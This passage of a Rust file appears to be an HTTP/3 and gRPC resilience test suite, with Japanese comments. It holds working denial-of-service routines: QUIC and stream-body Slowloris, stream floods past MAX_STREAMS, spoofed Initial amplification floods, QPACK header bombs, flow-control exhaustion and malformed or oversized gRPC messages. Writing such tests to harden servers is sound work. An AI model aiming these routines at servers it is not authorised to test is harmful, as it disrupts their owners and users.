        Err(_) => {}
    }
}

fn drain_events(session: &mut H3Session) -> (Option<u16>, bool) {
    let mut status = None;
    let mut finished = false;
    loop {
        match session.h3.poll(&mut session.conn) {
            Ok((_id, quiche::h3::Event::Headers { list, .. })) => {
                for h in &list {
                    if h.name() == b":status" {
                        status = std::str::from_utf8(h.value())
                            .ok()
                            .and_then(|s| s.parse().ok());
                    }
                }
            }
            Ok((id, quiche::h3::Event::Data)) => {
                while let Ok(_n) = session.h3.recv_body(&mut session.conn, id, &mut session.buf) {}
            }
            Ok((_id, quiche::h3::Event::Finished)) => {
                finished = true;
            }
            Ok((_id, quiche::h3::Event::Reset(_))) => {
                finished = true;
            }
            Ok(_) => {}
            Err(quiche::h3::Error::Done) => break,
            Err(_) => {
                finished = true;
                break;
            }
        }
    }
    (status, finished)
}

fn grpc_base_headers(host: &str, path: &str) -> Vec<quiche::h3::Header> {
    vec![
        quiche::h3::Header::new(b":method", b"POST"),
        quiche::h3::Header::new(b":path", path.as_bytes()),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
        quiche::h3::Header::new(b"content-type", b"application/grpc"),
        quiche::h3::Header::new(b"te", b"trailers"),
    ]
}

/// F-93: 不正 LPM（長さ偽装）を HTTP/3 で送りクラッシュしないこと。
fn grpc_malformed(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 15_000)?;
    let headers = grpc_base_headers(host, path);
    // flags=0 + length=0x00080000 (512KiB) + 短いボディ（宣言と不一致）
    let mut body = vec![0u8, 0x00, 0x08, 0x00, 0x00];
    body.extend_from_slice(b"BAD");

    let stream_id = session.h3.send_request(&mut session.conn, &headers, false)?;
    session
        .h3
        .send_body(&mut session.conn, stream_id, &body, true)?;
    pump_io(&mut session);

    let start = Instant::now();
    let mut last_status = None;
    while start.elapsed() < Duration::from_secs(8) {
        pump_io(&mut session);
        let (st, fin) = drain_events(&mut session);
        if st.is_some() {
            last_status = st;
        }
        if fin || session.conn.is_closed() {
            break;
        }
    }
    Ok(format!("status={:?} closed={}", last_status, session.conn.is_closed()))
}

/// F-93: クライアントから grpc-status / grpc-message をスプーフィング。
fn grpc_header_spoof(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 15_000)?;
    let mut headers = grpc_base_headers(host, path);
    headers.push(quiche::h3::Header::new(b"grpc-status", b"0"));
    headers.push(quiche::h3::Header::new(b"grpc-message", b"spoofed"));

    // 最小 LPM: flags=0 length=2 body={}
    let body = [0u8, 0, 0, 0, 2, b'{', b'}'];
    let stream_id = session.h3.send_request(&mut session.conn, &headers, false)?;
    session
        .h3
        .send_body(&mut session.conn, stream_id, &body, true)?;
    pump_io(&mut session);

    let start = Instant::now();
    let mut last_status = None;
    while start.elapsed() < Duration::from_secs(8) {
        pump_io(&mut session);
        let (st, fin) = drain_events(&mut session);
        if st.is_some() {
            last_status = st;
        }
        if fin || session.conn.is_closed() {
            break;
        }
    }
    Ok(format!("status={:?}", last_status))
}

/// F-93: gRPC LPM を 1 バイトずつ極端に遅く送信（QUIC Slowloris）。
fn grpc_slowloris(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 30_000)?;
    let headers = grpc_base_headers(host, path);
    // LPM: flags=0 length=16 + 16 バイトペイロード
    let mut body = vec![0u8, 0, 0, 0, 16];
    body.extend_from_slice(b"AAAAAAAAAAAAAAAA");

    let stream_id = session.h3.send_request(&mut session.conn, &headers, false)?;
    pump_io(&mut session);

    // 1 バイトずつ ~150ms 間隔で送信（全体 ~3s）
    let mut sent = 0usize;
    for (i, byte) in body.iter().enumerate() {
        let fin = i + 1 == body.len();
        match session
            .h3
            .send_body(&mut session.conn, stream_id, &[*byte], fin)
        {
            Ok(n) => sent += n,
            Err(e) => {
                return Ok(format!("send_stopped early err={} sent={}", e, sent));
            }
        }
        pump_io(&mut session);
        let _ = drain_events(&mut session);
        if session.conn.is_closed() {
            return Ok(format!("conn_closed mid_slowloris sent={}", sent));
        }
        std::thread::sleep(Duration::from_millis(150));
    }

    let start = Instant::now();
    let mut last_status = None;
    while start.elapsed() < Duration::from_secs(5) {
        pump_io(&mut session);
        let (st, fin) = drain_events(&mut session);
        if st.is_some() {
            last_status = st;
        }
        if fin || session.conn.is_closed() {
            break;
        }
    }
    Ok(format!("sent={} status={:?}", sent, last_status))
}

/// F-93: gRPC 通信途中にストリームを RESET（STOP_SENDING / RESET_STREAM 相当）。
fn grpc_stream_reset(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 15_000)?;
    let headers = grpc_base_headers(host, path);
    // 不完全 LPM（length=32 を宣言し 3 バイトだけ送る）
    let partial = [0u8, 0, 0, 0, 32, b'A', b'B', b'C'];
    let stream_id = session.h3.send_request(&mut session.conn, &headers, false)?;
    session
        .h3
        .send_body(&mut session.conn, stream_id, &partial, false)?;
    pump_io(&mut session);
    let _ = drain_events(&mut session);

    // ストリームをリセット
    let _ = session
        .conn
        .stream_shutdown(stream_id, quiche::Shutdown::Write, 0);
    let _ = session
        .conn
        .stream_shutdown(stream_id, quiche::Shutdown::Read, 0);
    pump_io(&mut session);

    // 少し待ってから生存用に何もしない（health はプローブ側）
    let start = Instant::now();
    while start.elapsed() < Duration::from_secs(2) {
        pump_io(&mut session);
        let _ = drain_events(&mut session);
        if session.conn.is_closed() {
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    Ok(format!(
        "reset stream_id={} closed={}",
        stream_id,
        session.conn.is_closed()
    ))
}

/// F-96: 複数ソースポートから Initial を連打し、応答肥大化（増幅）を計量する。
/// 真の IP spoof は CAP_NET_RAW が必要なため、別 ephemeral ポートからの Initial flood で近似。
fn amplification_spoof(host: &str, port: u16) -> Result<String, Box<dyn std::error::Error>> {
    let peer = resolve(host, port)?;
    let mut total_sent = 0u64;
    let mut total_recv = 0u64;
    let mut sockets = Vec::new();

    // 16 ソースポートから同時に Initial 風パケットを送る
    for _ in 0..16 {
        let socket = UdpSocket::bind("0.0.0.0:0")?;
        socket.set_read_timeout(Some(Duration::from_millis(200)))?;
        socket.set_write_timeout(Some(Duration::from_secs(2)))?;
        socket.connect(peer)?;
        sockets.push(socket);
    }

    let mut pkt = vec![0u8; 1200];
    pkt[0] = 0xc0;
    pkt[1..5].copy_from_slice(&1u32.to_be_bytes());
    pkt[5] = 8;
    pkt[14] = 0;

    for round in 0..8 {
        for (si, socket) in sockets.iter().enumerate() {
            getrandom::getrandom(&mut pkt[6..14]).ok();
            pkt[15] = ((round * 16 + si) & 0xff) as u8;
            getrandom::getrandom(&mut pkt[16..]).ok();
            if let Ok(n) = socket.send(&pkt) {
                total_sent += n as u64;
            }
        }
    }

    // 応答を収集（増幅比測定）
    let start = Instant::now();
    let mut buf = [0u8; 65535];
    while start.elapsed() < Duration::from_secs(3) {
        for socket in &sockets {
            match socket.recv(&mut buf) {
                Ok(n) => total_recv += n as u64,
                Err(_) => {}
            }
        }
    }

    let ratio = if total_sent == 0 {
        0.0
    } else {
        total_recv as f64 / total_sent as f64
    };
    let strict = env::var("AMPLIFICATION_STRICT")
        .map(|v| v != "0" && v != "false")
        .unwrap_or(true);
    let detail = format!(
        "sent={} recv={} ratio={:.3} sockets={}",
        total_sent,
        total_recv,
        ratio,
        sockets.len()
    );
    if strict && ratio > 3.0 && total_sent > 0 {
        return Err(format!("AMPLIFICATION_EXCEEDED {}", detail).into());
    }
    Ok(detail)
}

/// F-96: データ無し/最小ストリームを MAX_STREAMS 付近まで大量オープン（QUIC Slowloris）。
fn max_streams_attack(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 30_000)?;
    let mut opened = 0usize;
    let mut refused = 0usize;
    // 既定 initial_max_streams_bidi=100 を超える試行
    for i in 0..150 {
        let headers = vec![
            quiche::h3::Header::new(b":method", b"GET"),
            quiche::h3::Header::new(b":path", path.as_bytes()),
            quiche::h3::Header::new(b":authority", host.as_bytes()),
            quiche::h3::Header::new(b":scheme", b"https"),
            quiche::h3::Header::new(b"x-stream-idx", format!("{}", i).as_bytes()),
        ];
        // fin=false でストリームを開いたまま維持
        match session.h3.send_request(&mut session.conn, &headers, false) {
            Ok(_sid) => opened += 1,
            Err(_) => {
                refused += 1;
                break;
            }
        }
        pump_io(&mut session);
        let _ = drain_events(&mut session);
        if session.conn.is_closed() {
            break;
        }
    }
    // 少し保持してから解放（生存確認はプローブ側）
    let start = Instant::now();
    while start.elapsed() < Duration::from_secs(2) {
        pump_io(&mut session);
        let _ = drain_events(&mut session);
        if session.conn.is_closed() {
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    Ok(format!(
        "opened={} refused={} closed={}",
        opened,
        refused,
        session.conn.is_closed()
    ))
}

/// F-96: 正規ハンドシェイク後に別ソースポートから同一 DCID 風パケットを送り
/// connection migration spoof を刺激する。
fn migration_spoof(host: &str, port: u16) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 15_000)?;
    // 正規トラフィックを 1 リクエスト送る
    let headers = vec![
        quiche::h3::Header::new(b":method", b"GET"),
        quiche::h3::Header::new(b":path", b"/"),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
    ];
    let _ = session.h3.send_request(&mut session.conn, &headers, true);
    pump_io(&mut session);
    let _ = drain_events(&mut session);

    // サーバが観測した DCID はクライアント SCID とは別。short-header 風の偽パケットを
    // 別ソケット（別 4-tuple）から大量送信してマイグレーション検証を刺激する。
    let peer = session.peer_addr;
    let mut spoof_sent = 0usize;
    for _ in 0..5 {
        let sock = UdpSocket::bind("0.0.0.0:0")?;
        sock.set_write_timeout(Some(Duration::from_secs(1)))?;
        sock.connect(peer)?;
        let mut pkt = [0u8; 120];
        for _ in 0..40 {
            pkt[0] = 0x40; // short header
            getrandom::getrandom(&mut pkt[1..]).ok();
            if sock.send(&pkt).is_ok() {
                spoof_sent += 1;
            }
        }
    }

    // 正規接続が生存しているか（または安全に閉じたか）を確認
    let start = Instant::now();
    while start.elapsed() < Duration::from_secs(2) {
        pump_io(&mut session);
        let _ = drain_events(&mut session);
        std::thread::sleep(Duration::from_millis(50));
    }
    Ok(format!(
        "spoof_sent={} conn_closed={}",
        spoof_sent,
        session.conn.is_closed()
    ))
}

/// F-96: QPACK 動的テーブル非同期参照の近似 — 巨大・多数ヘッダを複数ストリームで
/// ほぼ同時に送り、エンコーダ/デコーダ状態の破壊耐性を検証する。
fn qpack_async_ref(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 20_000)?;
    let big = "Q".repeat(2048);
    let mut opened = 0usize;
    for i in 0..12 {
        let mut headers = vec![
            quiche::h3::Header::new(b":method", b"GET"),
            quiche::h3::Header::new(b":path", path.as_bytes()),
            quiche::h3::Header::new(b":authority", host.as_bytes()),
            quiche::h3::Header::new(b":scheme", b"https"),
        ];
        // 同一名の巨大ヘッダを繰り返し（動的テーブル挿入 + 参照を誘発）
        for j in 0..8 {
            let name = format!("x-qpack-{}-{}", i, j % 3);
            headers.push(quiche::h3::Header::new(name.as_bytes(), big.as_bytes()));
        }
        match session.h3.send_request(&mut session.conn, &headers, true) {
            Ok(_) => opened += 1,
            Err(e) => {
                return Ok(format!("stopped early err={} opened={}", e, opened));
            }
        }
        // 意図的に pump を遅らせて順序逆転風の負荷を作る
        if i % 3 == 0 {
            pump_io(&mut session);
            let _ = drain_events(&mut session);
        }
    }
    let start = Instant::now();
    let mut last_status = None;
    while start.elapsed() < Duration::from_secs(5) {
        pump_io(&mut session);
        let (st, fin) = drain_events(&mut session);
        if st.is_some() {
            last_status = st;
        }
        if session.conn.is_closed() || fin {
            break;
        }
    }
    Ok(format!(
        "opened={} status={:?} closed={}",
        opened,
        last_status,
        session.conn.is_closed()
    ))
}

/// F-97: :authority=正常 SNI host、Host=evil.example の不一致を送り 400 を期待
fn authority_host_mismatch(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 15_000)?;
    let headers = vec![
        quiche::h3::Header::new(b":method", b"GET"),
        quiche::h3::Header::new(b":path", path.as_bytes()),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
        quiche::h3::Header::new(b"host", b"evil.example"),
    ];
    let stream_id = session
        .h3
        .send_request(&mut session.conn, &headers, true)?;
    pump_io(&mut session);
    let start = Instant::now();
    let mut status: Option<u16> = None;
    while start.elapsed() < Duration::from_secs(8) {
        pump_io(&mut session);
        let (st, fin) = drain_events(&mut session);
        if st.is_some() {
            status = st;
        }
        if fin || session.conn.is_closed() {
            break;
        }
        let _ = stream_id;
    }
    match status {
        Some(400) => Ok(format!("status=400 (expected)")),
        Some(s) => Err(format!("expected 400 for authority/Host mismatch, got {}", s).into()),
        None => Err("no status for authority/Host mismatch".into()),
    }
}

/// F-97 S-H3-14: 接続確立後にストリームボディを 1 バイトずつ極遅送信（Stream Body Slowloris）
fn stream_body_slowloris(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 30_000)?;
    let headers = vec![
        quiche::h3::Header::new(b":method", b"POST"),
        quiche::h3::Header::new(b":path", path.as_bytes()),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
        quiche::h3::Header::new(b"content-type", b"application/octet-stream"),
        // 大きめ CL を宣言しボディを極遅で送る
        quiche::h3::Header::new(b"content-length", b"64"),
    ];
    let stream_id = session
        .h3
        .send_request(&mut session.conn, &headers, false)?;
    pump_io(&mut session);

    let payload = b"SLOWLORIS-BODY-BYTES-XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX";
    let mut sent = 0usize;
    for &byte in payload.iter().take(64) {
        match session
            .h3
            .send_body(&mut session.conn, stream_id, &[byte], sent + 1 >= 64)
        {
            Ok(n) => sent += n,
            Err(e) => {
                return Ok(format!("stopped early sent={} err={}", sent, e));
            }
        }
        pump_io(&mut session);
        let _ = drain_events(&mut session);
        std::thread::sleep(Duration::from_millis(80));
        if session.conn.is_closed() {
            break;
        }
    }
    let start = Instant::now();
    while start.elapsed() < Duration::from_secs(3) {
        pump_io(&mut session);
        let _ = drain_events(&mut session);
        if session.conn.is_closed() {
            break;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    Ok(format!(
        "sent={} closed={}",
        sent,
        session.conn.is_closed()
    ))
}

/// F-99: gRPC over HTTP/3 経路への QPACK 動的テーブル・巨大ヘッダ連打
fn grpc_qpack_bomb(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 30_000)?;
    let big = "Q".repeat(2048);
    let mut opened = 0usize;
    let mut stopped_err = None;
    for i in 0..30 {
        let mut headers = grpc_base_headers(host, path);
        for j in 0..12 {
            let name = format!("x-h3-grpc-qpack-{}-{}", i, j);
            headers.push(quiche::h3::Header::new(name.as_bytes(), big.as_bytes()));
        }
        // 最小 LPM
        let body = [0u8, 0, 0, 0, 2, b'{', b'}'];
        match session.h3.send_request(&mut session.conn, &headers, false) {
            Ok(sid) => {
                opened += 1;
                let _ = session
                    .h3
                    .send_body(&mut session.conn, sid, &body, true);
            }
            Err(e) => {
                stopped_err = Some(format!("{}", e));
                break;
            }
        }
        if i % 3 == 0 {
            pump_io(&mut session);
            let _ = drain_events(&mut session);
        }
        if session.conn.is_closed() {
            break;
        }
    }
    let start = Instant::now();
    while start.elapsed() < Duration::from_secs(4) {
        pump_io(&mut session);
        let _ = drain_events(&mut session);
        if session.conn.is_closed() {
            break;
        }
    }
    Ok(format!(
        "opened={} err={:?} closed={}",
        opened,
        stopped_err,
        session.conn.is_closed()
    ))
}

/// F-99: gRPC over HTTP/3 で MAX_CONCURRENT_STREAMS 超バースト
fn grpc_max_streams(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 30_000)?;
    let body = [0u8, 0, 0, 0, 2, b'{', b'}'];
    let mut opened = 0usize;
    let mut stopped_err = None;
    for _ in 0..80 {
        let headers = grpc_base_headers(host, path);
        match session.h3.send_request(&mut session.conn, &headers, false) {
            Ok(sid) => {
                opened += 1;
                let _ = session
                    .h3
                    .send_body(&mut session.conn, sid, &body, true);
            }
            Err(e) => {
                stopped_err = Some(format!("{}", e));
                break;
            }
        }
        if opened % 8 == 0 {
            pump_io(&mut session);
            let _ = drain_events(&mut session);
        }
        if session.conn.is_closed() {
            break;
        }
    }
    let start = Instant::now();
    while start.elapsed() < Duration::from_secs(5) {
        pump_io(&mut session);
        let _ = drain_events(&mut session);
        if session.conn.is_closed() {
            break;
        }
    }
    Ok(format!(
        "opened={} err={:?} closed={}",
        opened,
        stopped_err,
        session.conn.is_closed()
    ))
}

/// F-99: ヘッダ完了後ボディを送らず長時間保持（half-closed hold）
fn grpc_half_closed(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 30_000)?;
    let headers = grpc_base_headers(host, path);
    // fin=false でヘッダのみ送信
    let stream_id = session
        .h3
        .send_request(&mut session.conn, &headers, false)?;
    pump_io(&mut session);
    let _ = drain_events(&mut session);

    // ボディを送らず ~8 秒保持
    let start = Instant::now();
    while start.elapsed() < Duration::from_secs(8) {
        pump_io(&mut session);
        let _ = drain_events(&mut session);
        if session.conn.is_closed() {
            return Ok(format!(
                "conn_closed early stream_id={} held_ms={}",
                stream_id,
                start.elapsed().as_millis()
            ));
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    // 最後に部分ボディ + fin
    let partial = [0u8, 0, 0, 0, 16];
    let _ = session
        .h3
        .send_body(&mut session.conn, stream_id, &partial, true);
    pump_io(&mut session);
    let _ = drain_events(&mut session);
    Ok(format!(
        "held_ms={} stream_id={} closed={}",
        start.elapsed().as_millis(),
        stream_id,
        session.conn.is_closed()
    ))
}

/// F-99: 不正タイミングの trailer 風ヘッダ（初期 HEADERS に grpc-status を混ぜる）
fn grpc_malicious_trailers(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 15_000)?;
    let mut headers = grpc_base_headers(host, path);
    // リクエスト HEADERS にレスポンス用 trailer を混入
    headers.push(quiche::h3::Header::new(b"grpc-status", b"0"));
    headers.push(quiche::h3::Header::new(b"grpc-message", b"premature-trailer"));
    headers.push(quiche::h3::Header::new(b"trailer", b"grpc-status,grpc-message"));

    // 不完全 LPM（length 宣言と不一致）
    let body = [0u8, 0, 0, 0, 0x20, b'P', b'A', b'R', b'T'];
    let stream_id = session.h3.send_request(&mut session.conn, &headers, false)?;
    session
        .h3
        .send_body(&mut session.conn, stream_id, &body, true)?;
    pump_io(&mut session);

    let start = Instant::now();
    let mut last_status = None;
    while start.elapsed() < Duration::from_secs(8) {
        pump_io(&mut session);
        let (st, fin) = drain_events(&mut session);
        if st.is_some() {
            last_status = st;
        }
        if fin || session.conn.is_closed() {
            break;
        }
    }
    Ok(format!("status={:?} closed={}", last_status, session.conn.is_closed()))
}

/// F-99: gRPC-Web over HTTP/3 不正ボディ（5 バイト未満）
fn grpc_web_malformed(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 15_000)?;
    let headers = vec![
        quiche::h3::Header::new(b":method", b"POST"),
        quiche::h3::Header::new(b":path", path.as_bytes()),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
        quiche::h3::Header::new(b"content-type", b"application/grpc-web"),
        quiche::h3::Header::new(b"accept", b"application/grpc-web"),
    ];
    let body = b"bad";
    let stream_id = session.h3.send_request(&mut session.conn, &headers, false)?;
    session
        .h3
        .send_body(&mut session.conn, stream_id, body, true)?;
    pump_io(&mut session);

    let start = Instant::now();
    let mut last_status = None;
    while start.elapsed() < Duration::from_secs(8) {
        pump_io(&mut session);
        let (st, fin) = drain_events(&mut session);
        if st.is_some() {
            last_status = st;
        }
        if fin || session.conn.is_closed() {
            break;
        }
    }
    Ok(format!("status={:?}", last_status))
}

/// F-99: gRPC-Web-Text over HTTP/3 巨大 Base64 DOS
fn grpc_web_large_b64(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 30_000)?;
    let headers = vec![
        quiche::h3::Header::new(b":method", b"POST"),
        quiche::h3::Header::new(b":path", path.as_bytes()),
        quiche::h3::Header::new(b":authority", host.as_bytes()),
        quiche::h3::Header::new(b":scheme", b"https"),
        quiche::h3::Header::new(b"content-type", b"application/grpc-web-text"),
        quiche::h3::Header::new(b"accept", b"application/grpc-web-text"),
    ];
    // ~200KB の 'A' を base64 風（有効 alphabet）で送る
    let raw = vec![b'A'; 200 * 1024];
    // 簡易 base64（std 無しの環境でも動くよう手動エンコード相当: そのまま 'A' 連打でも
    // デコーダを刺激する。正式 base64 に近い長さを確保）
    let b64: String = {
        // 標準 base64 アルファベットで埋める
        const ALPH: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut out = String::with_capacity(raw.len() * 4 / 3 + 4);
        for chunk in raw.chunks(3) {
            let b0 = chunk[0] as u32;
            let b1 = chunk.get(1).copied().unwrap_or(0) as u32;
            let b2 = chunk.get(2).copied().unwrap_or(0) as u32;
            let n = (b0 << 16) | (b1 << 8) | b2;
            out.push(ALPH[((n >> 18) & 63) as usize] as char);
            out.push(ALPH[((n >> 12) & 63) as usize] as char);
            if chunk.len() > 1 {
                out.push(ALPH[((n >> 6) & 63) as usize] as char);
            } else {
                out.push('=');
            }
            if chunk.len() > 2 {
                out.push(ALPH[(n & 63) as usize] as char);
            } else {
                out.push('=');
            }
        }
        out
    };

    let stream_id = session.h3.send_request(&mut session.conn, &headers, false)?;
    // 大きめボディをチャンク送信
    let bytes = b64.as_bytes();
    let mut sent = 0usize;
    const CHUNK: usize = 16 * 1024;
    while sent < bytes.len() {
        let end = (sent + CHUNK).min(bytes.len());
        let fin = end >= bytes.len();
        match session
            .h3
            .send_body(&mut session.conn, stream_id, &bytes[sent..end], fin)
        {
            Ok(n) => sent += n,
            Err(e) => {
                return Ok(format!("send_stopped sent={} err={}", sent, e));
            }
        }
        pump_io(&mut session);
        let _ = drain_events(&mut session);
        if session.conn.is_closed() {
            break;
        }
    }

    let start = Instant::now();
    let mut last_status = None;
    while start.elapsed() < Duration::from_secs(10) {
        pump_io(&mut session);
        let (st, fin) = drain_events(&mut session);
        if st.is_some() {
            last_status = st;
        }
        if fin || session.conn.is_closed() {
            break;
        }
    }
    Ok(format!(
        "sent={} status={:?} closed={}",
        sent,
        last_status,
        session.conn.is_closed()
    ))
}

/// F-97 S-H3-15: 巨大・ユニークなヘッダを大量送信し QPACK 動的テーブル枯渇を誘発
fn qpack_memory_exhaustion(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 30_000)?;
    let big = "M".repeat(1024);
    let mut opened = 0usize;
    let mut stopped_err = None;
    for i in 0..40 {
        let mut headers = vec![
            quiche::h3::Header::new(b":method", b"GET"),
            quiche::h3::Header::new(b":path", path.as_bytes()),
            quiche::h3::Header::new(b":authority", host.as_bytes()),
            quiche::h3::Header::new(b":scheme", b"https"),
        ];
        // すべてユニークなヘッダ名で動的テーブル挿入を強制
        for j in 0..16 {
            let name = format!("x-qpack-mem-{}-{}", i, j);
            headers.push(quiche::h3::Header::new(name.as_bytes(), big.as_bytes()));
        }
        match session.h3.send_request(&mut session.conn, &headers, true) {
            Ok(_) => opened += 1,
            Err(e) => {
                stopped_err = Some(format!("{}", e));
                break;
            }
        }
        if i % 4 == 0 {
            pump_io(&mut session);
            let _ = drain_events(&mut session);
        }
        if session.conn.is_closed() {
            break;
        }
    }
    let start = Instant::now();
    while start.elapsed() < Duration::from_secs(4) {
        pump_io(&mut session);
        let _ = drain_events(&mut session);
        if session.conn.is_closed() {
            break;
        }
    }
    Ok(format!(
        "opened={} err={:?} closed={}",
        opened,
        stopped_err,
        session.conn.is_closed()
    ))
}

/// F-101 S-H3-17: QUIC フロー制御限界突破刺激（MAX_DATA / MAX_STREAM_DATA）。
///
/// quiche クライアントは送信時に peer のウィンドウを尊重するため、真の
/// FLOW_CONTROL_ERROR フレーム偽造はできない。代わりに:
/// 1. 多数の並行ストリームで大容量ボディを一気に送ろうとする
/// 2. 接続レベル・ストリームレベルの FC に突き当たるまでポンプ
/// 3. 接続が閉じられる／ストリームがリセットされる／Done で止まる、のいずれでも
///    クライアント側 panic なく完了し、サーバ生存は probe 側の post-health で確認
fn flow_control_violation(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 30_000)?;

    // 大きめボディ（接続ウィンドウを複数ストリームで圧迫）
    let chunk = vec![0x41u8; 64 * 1024]; // 64 KiB
    let streams_target = 32usize;
    let mut opened = 0usize;
    let mut total_sent = 0usize;
    let mut stream_ids: Vec<u64> = Vec::new();
    let mut stop_reason = String::from("completed");

    for i in 0..streams_target {
        let headers = vec![
            quiche::h3::Header::new(b":method", b"POST"),
            quiche::h3::Header::new(b":path", path.as_bytes()),
            quiche::h3::Header::new(b":authority", host.as_bytes()),
            quiche::h3::Header::new(b":scheme", b"https"),
            quiche::h3::Header::new(b"content-type", b"application/octet-stream"),
            // Content-Length は「意図した巨大アップロード」を示す
            quiche::h3::Header::new(b"content-length", b"2097152"), // 2 MiB
        ];
        match session.h3.send_request(&mut session.conn, &headers, false) {
            Ok(sid) => {
                opened += 1;
                stream_ids.push(sid);
            }
            Err(e) => {
                stop_reason = format!("send_request_err={}", e);
                break;
            }
        }
        pump_io(&mut session);
        if session.conn.is_closed() {
            stop_reason = "closed_during_open".into();
            break;
        }
        // 各ストリームにできるだけボディを詰める（fin=false のままウィンドウを埋める）
        if let Some(&sid) = stream_ids.last() {
            for _ in 0..8 {
                match session
                    .h3
                    .send_body(&mut session.conn, sid, &chunk, false)
                {
                    Ok(n) => {
                        total_sent += n;
                        if n == 0 {
                            break;
                        }
                    }
                    Err(quiche::h3::Error::Done) => break,
                    Err(e) => {
                        stop_reason = format!("send_body_err={} stream={}", e, i);
                        break;
                    }
                }
                pump_io(&mut session);
                if session.conn.is_closed() {
                    stop_reason = "closed_during_body".into();
                    break;
                }
            }
        }
        if session.conn.is_closed() {
            break;
        }
        let _ = drain_events(&mut session);
        if stop_reason != "completed" {
            break;
        }
    }

    // 残りのウィンドウを埋める追加ラウンド
    let start = Instant::now();
    while start.elapsed() < Duration::from_secs(5) && !session.conn.is_closed() {
        let mut any = false;
        for &sid in &stream_ids {
            match session.h3.send_body(&mut session.conn, sid, &chunk, false) {
                Ok(n) if n > 0 => {
                    total_sent += n;
                    any = true;
                }
                Ok(_) => {}
                Err(quiche::h3::Error::Done) => {}
                Err(e) => {
                    stop_reason = format!("flood_err={}", e);
                    break;
                }
            }
        }
        pump_io(&mut session);
        let _ = drain_events(&mut session);
        if !any {
            // 全ストリーム FC ブロック — ウィンドウ枯渇を観測
            if stop_reason == "completed" {
                stop_reason = "flow_control_blocked".into();
            }
            break;
        }
    }

    // 最終 drain
    let drain_start = Instant::now();
    while drain_start.elapsed() < Duration::from_secs(2) {
        pump_io(&mut session);
        let _ = drain_events(&mut session);
        if session.conn.is_closed() {
            if stop_reason == "completed" || stop_reason == "flow_control_blocked" {
                stop_reason = format!("{},conn_closed", stop_reason);
            }
            break;
        }
    }

    Ok(format!(
        "opened={} total_sent={} closed={} reason={}",
        opened,
        total_sent,
        session.conn.is_closed(),
        stop_reason
    ))
}

/// F-103 S-G-H3-09: 巨大 gRPC メッセージを HTTP/3 で送り OOM/crash しないこと。
fn grpc_oversized(
    host: &str,
    port: u16,
    path: &str,
) -> Result<String, Box<dyn std::error::Error>> {
    let mut session = establish_h3(host, port, 30_000)?;
    let headers = grpc_base_headers(host, path);
    // 2 MiB LPM（flags=0 + length + payload）— プロキシのボディ上限/FC を刺激
    let payload_len = 2 * 1024 * 1024usize;
    let mut body = Vec::with_capacity(5 + payload_len.min(256 * 1024));
    body.push(0u8);
    body.extend_from_slice(&(payload_len as u32).to_be_bytes());
    // 実送信は 256 KiB までに抑え、宣言長との不一致でも巨大処理を誘発
    let send_len = 256 * 1024;
    body.extend(std::iter::repeat(b'O').take(send_len));

    let stream_id = session.h3.send_request(&mut session.conn, &headers, false)?;
    let mut offset = 0usize;
    let mut total_sent = 0usize;
    let mut stall_rounds = 0u32;
    while offset < body.len() {
        let end = (offset + 16 * 1024).min(body.len());
        let fin = end == body.len();
        match session
            .h3
            .send_body(&mut session.conn, stream_id, &body[offset..end], fin)
        {
            Ok(n) => {
                if n == 0 {
                    stall_rounds += 1;
                    pump_io(&mut session);
                    let _ = drain_events(&mut session);
                    if stall_rounds > 64 || session.conn.is_closed() {
                        break;
                    }
                    continue;
                }
                stall_rounds = 0;
                total_sent += n;
                offset += n;
            }
            Err(quiche::h3::Error::Done) => {
                stall_rounds += 1;
                pump_io(&mut session);
                let _ = drain_events(&mut session);
                if stall_rounds > 64 || session.conn.is_closed() {
                    break;
                }
            }
            Err(e) => {
                return Ok(format!(
